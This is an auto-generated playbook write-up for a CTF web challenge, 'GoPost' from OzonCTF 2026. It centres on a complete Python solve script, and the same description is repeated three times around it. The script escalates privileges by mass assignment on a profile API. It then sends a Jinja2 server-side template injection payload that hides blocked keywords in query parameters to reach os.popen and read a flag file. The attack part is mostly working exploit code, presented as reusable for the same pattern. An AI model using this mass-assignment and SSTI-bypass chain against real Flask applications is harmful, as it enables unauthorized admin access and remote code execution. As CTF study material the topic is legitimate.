# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-108B5C894E1B7CC7`
> Repository: bysmaks/OzonCTF-2026
> Original path: web/gosha_post/solve/solve.py
> Source: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/web/gosha_post/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** OzonCTF 2026
**Difficulty:** 

## Description

GoPost — two-step exploit
  Step 1: Mass assignment via PATCH /api/profile  ->  role='courier' -> role='admin'
  Step 2: SSTI filter bypass via request.args     ->  RCE, read /flag.txt

Filter blocks all obvious Jinja2 built-ins (cycler, lipsum, joiner, namespace, url_for).
Bypass: use Flask-injected global `get_flashed_messages`, whose __globals__ lives in
flask/helpers.py — which imports os at module level.

## Concept

GoPost — two-step exploit
  Step 1: Mass assignment via PATCH /api/profile  ->  role='courier' -> role='admin'
  Step 2: SSTI filter bypass via request.args     ->  RCE, read /flag.txt

Filter blocks all obvious Jinja2 built-ins (cycler, lipsum, joiner, namespace, url_for).
Bypass: use Flask-injected global `get_flashed_messages`, whose __globals__ lives in
flask/helpers.py — which imports os at module level.

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- web_exploitation
- Python
- Flask

## Tools

python, strings

## Phases

### analysis: Review the documented script

GoPost — two-step exploit
  Step 1: Mass assignment via PATCH /api/profile  ->  role='courier' -> role='admin'
  Step 2: SSTI filter bypass via request.args     ->  RCE, read /flag.txt

Filter blocks all obvious Jinja2 built-ins (cycler, lipsum, joiner, namespace, url_for).
Bypass: use Flask-injected global `get_flashed_messages`, whose __globals__ lives in
flask/helpers.py — which imports os at module level.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
GoPost — two-step exploit
  Step 1: Mass assignment via PATCH /api/profile  ->  role='courier' -> role='admin'
  Step 2: SSTI filter bypass via request.args     ->  RCE, read /flag.txt

Filter blocks all obvious Jinja2 built-ins (cycler, lipsum, joiner, namespace, url_for).
Bypass: use Flask-injected global `get_flashed_messages`, whose __globals__ lives in
flask/helpers.py — which imports os at module level.
"""

import sys
import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:7341"

s = requests.Session()

# ── Step 0: register + login ──────────────────────────────────────────────────
USERNAME = "gosha_hax"
PASSWORD = <REDACTED_SECRET>"

print(f"[*] Target: {BASE}")

r = s.post(f"{BASE}/register", data={"username": USERNAME, "password": PASSWORD})
assert r.status_code in (200, 302), f"register failed: {r.status_code}"

r = s.post(f"{BASE}/login", data={"username": USERNAME, "password": PASSWORD},
           allow_redirects=False)
assert r.status_code == 302, f"login failed: {r.status_code}"
print(f"[+] Logged in as {USERNAME!r}")

# ── Step 1: mass assignment — set role=admin ──────────────────────────────────
# PATCH /api/profile accepts any JSON key matching ^[a-z_]+$ and is NOT
# limited to {username, bio}. The 'role' column passes the filter unblocked.
r = s.patch(
    f"{BASE}/api/profile",
    json={"bio": "definitely just a regular courier", "role": "admin"},
)
assert r.status_code == 200 and r.json().get("ok"), f"profile update failed: {r.text}"
print(f"[+] Mass assignment OK — updated: {r.json()['updated']}")

# ── Step 2: SSTI via get_flashed_messages + request.args bypass ──────────────
#
# All obvious Jinja2 built-ins are blocked: cycler, lipsum, joiner, namespace, url_for.
# Flask also injects get_flashed_messages into every template context.
# get_flashed_messages is defined in flask/helpers.py, which imports os.
# Therefore: get_flashed_messages.__globals__['os'] == 
#
# Filter only inspects request.form['template'].
# request.args (query string) is invisible to the filter but visible to Jinja2.
# Pass all blocked strings (__globals__, __getitem__, os, command) via query params.
#
# Template (contains NO blocked word):
#   get_flashed_messages
#     |attr(request.args.a)           →  __globals__
#     |attr(request.args.b)(         →  __getitem__(
#       request.args.c)              →    'os')
#     |attr('popen')(request.args.d) →  .popen('cat /flag.txt')
#     |attr('read')()                →  .read()
#
PAYLOAD = (
    "{{get_flashed_messages"
    "|attr(request.args.a)"
    "|attr(request.args.b)(request.args.c)"
    "|attr('popen')(request.args.d)"
    "|attr('read')()"
    "}}"
)
PARAMS = {
    "a": "__globals__",
    "b": "__getitem__",
    "c": "os",
    "d": "cat /flag.txt",
}

r = s.post(
    f"{BASE}/admin/notify-preview",
    data={"template": PAYLOAD},
    params=PARAMS,
)
assert r.status_code == 200, f"notify-preview failed: {r.status_code} {r.text}"

result = r.json()
if "output" in result:
    print(f"[+] Flag: {result['output'].strip()}")
else:
    print(f"[-] Unexpected: {result}")
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bysmaks/OzonCTF-2026`
- Path: `web/gosha_post/solve/solve.py`
- Commit: `22aac9853fdfd7b15458e4305df45b106a5b70d4`
- URL: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/web/gosha_post/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
